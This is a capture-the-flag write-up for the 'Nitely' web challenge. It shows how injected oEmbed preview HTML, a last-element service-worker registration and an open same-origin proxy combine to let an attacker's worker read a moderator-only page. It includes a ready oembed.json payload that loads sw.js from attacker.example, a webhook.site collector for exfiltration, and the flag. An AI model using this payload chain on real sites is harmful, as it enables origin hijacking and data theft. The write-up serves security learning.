## Nitely 

* This challenge consists of a simple URL generator website that takes a normal looking URL and converts it into a seemingly suspicious one, inspired by [Creepylink](https://creepylink.com/)
* A bot exists that takes a few seconds to approve our submission before our scary looking URL is generated:
<img width="907" height="450" alt="image" src="https://github.com/user-attachments/assets/ccdca4b6-d84a-4c91-b702-14fe427c3dc6" />

* The bots submission workflow can be traced through `app.py`:
```
User submits form
-> POST /links
-> fetch_preview(destination) -> preview_html ( {% if link.preview_html %}{{ link.preview_html|safe }}{% endif %} )
-> dispatch_review()
-> POST BOT_URL/jobs  
-> redirect user to /submitted/<id>?k=<signed token>
```
* Flag location can be found from `db.py`:
```
    count = db.execute("SELECT COUNT(*) AS n FROM private_links").fetchone()["n"]
        if count == 0:
            db.execute(
                "INSERT OR IGNORE INTO private_links (label, value) VALUES (?, ?)",
                ("Production deploy key", app.config["FLAG"]),
            )
            db.execute(
                "INSERT OR IGNORE INTO private_links (label, value) VALUES (?, ?)",
                ("Review queue endpoint", "https://vault.internal/nitely/review-queue"),
            )
```

* Nothing reads `private_links` except `/internal/review`, and that route sits behind `mod_required` so in practice, the review bot is the only one that ever actually sees it.
* Now we can move on to analyzing the code, in `base.html` we can see:
```
<link class="preview-runtime" href="{{ url_for('preview_runtime') }}">
<script src="{{ url_for('static', filename='preview-bootstrap.js') }}" defer></script>
```

* Which is used to wire up the service worker in every page. Lets take a look at `preview-bootstrap.js`:
```
const runtimes = document.querySelectorAll(".preview-runtime");
const config = runtimes[runtimes.length - 1];
const script = config.getAttribute("href");
navigator.serviceWorker.register(script, { scope: "/" });
```
* What this does is find every element on the page with class `preview-runtime` and take the last element from that list, reads its `href` attribute as a plain string and registers it as a service worker with `Scope: "/"` for the entire origin.

* So if an attacker was somehow able to insert their own `<link class="preview-runtime" href="...">` into the page, it would pick their element instead of the real one from `base.html` and whatever URL sits in its href gets registered as a service worker covering the entire origin.
*  However, service workers by nature must be registered from the same origin as the page resitering them. An attacker would need to serve their worker script from nitelys own origin for their registration to succeed, which is where `/proxy` comes into play:

```
@app.get("/proxy")
def proxy():
    target = request.args.get("url", "").strip()
    parsed = urlparse(target)
    if parsed.scheme not in ("http", "https") or not parsed.netloc:
        abort(400)
    if not current_app.config["PROXY_ALLOW_PRIVATE"]:
        if host_is_private(parsed.hostname or ""):
            abort(403)

    req = Request(target, headers={"User-Agent": "NitelyPreview/1.0", "Accept": "*/*"})
    with build_opener(RedirectGuard(current_app.config["PROXY_ALLOW_PRIVATE"])).open(req, timeout=PROXY_TIMEOUT) as upstream:
        content_type = upstream.headers.get("Content-Type", "application/octet-stream")
        data = upstream.read(PROXY_MAX + 1)
    ...
    resp = Response(data, content_type=content_type)
```
* This is used to fetch assets from other origins and reserve them from nitely's own origin. 

* And we can also find the actual service worker script in `preview.js` that gives us a hint about oEmbed:
> Previews are generated from the destination's oEmbed metadata. Caches preview assets so link cards open instantly.

* This is how oEmbed fits into the bot workflow:
```
fetch_preview(destination)
  -> GET attacker.example (the submitted destination)
  -> parses <link rel="alternate" type="application/json+oembed" href="...oembed.json">
  -> GET https://attacker.example/oembed.json
  -> takes the html field from that JSON as preview_html
```

* We can now host our own [Exploit](solve) page with a service worker that reads `/internal/review` for us. `oembed.json` helps us serve the worker `sw.js` through the proxy:
```
{"html":"<a class=\"preview-runtime\" href=\"/proxy?url=https%3A%2F%2Fattacker.example%2Fsw.js\">Nitely</a>"}
```
* For our collector URL we can use something like `webhook.site` , in which our flag finally lands.

 ## Flag
 
 `nite{th3_l4st_runt1m3_w1ns}`
